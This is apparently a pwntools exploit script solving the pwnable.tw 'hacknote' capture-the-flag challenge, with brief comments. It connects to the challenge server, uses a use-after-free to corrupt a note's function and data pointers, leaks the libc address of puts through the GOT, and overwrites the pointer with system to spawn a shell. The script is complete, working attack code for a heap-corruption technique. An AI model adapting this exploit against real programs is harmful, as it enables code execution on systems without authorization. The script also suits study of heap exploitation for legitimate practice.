from pwn import *
#io = process("./hacknote")
#libc = ELF("/usr/lib/i386-linux-gnu/libc.so.6")

io = remote("chall.pwnable.tw", 10102)
libc = ELF("./libc_32.so.6")

def alloc(size, data):
    io.recvuntil(b"choice :") ; io.sendline(b"1") 
    io.recvuntil(b"size :") ; io.sendline(str(size).encode())
    io.recvuntil(b"Content :") ; io.send(data)
    io.recvuntil(b"Success !")

def free(idx):
    io.recvuntil(b"choice :") ; io.sendline(b"2") 
    io.recvuntil(b"Index :") ; io.sendline(str(idx).encode())

def call(idx):
    io.recvuntil(b"choice :") ; io.sendline(b"3") 
    io.recvuntil(b"Index :") ; io.sendline(str(idx).encode())

def leak(idx):
    call(idx)
    return u32(io.recv(4))

print_fun = 0x0804862b
puts_got = 0x0804a024

# alloc two chunks
for _ in range(2): alloc(16, b"A"*16)

# release them
for i in range(2): free(i)

# realloc dummy chunk0 and chunk2 to overwrite the pointer to data with a GOT entry
# we corrupt chunk0->fp (functio pointer) y chunk0->dp (data pointer)
alloc(8, p32(print_fun) + p32(puts_got))

# leak libc address
l = leak(0)
libc.address = l - libc.sym['puts']
system = libc.sym['system']

io.info("Libc base: 0x{:8x}".format(libc.address))
io.info("system: 0x{:8x}".format(system))

# ret2libc: once again, free and corrupt
# free(1) frees the chunk1 data (that is chunk0) and chunk1 node 
# we overwrite chunk0 with system
free(1)
alloc(8, p32(system) + b";sh\x00")
call(0)

io.interactive()
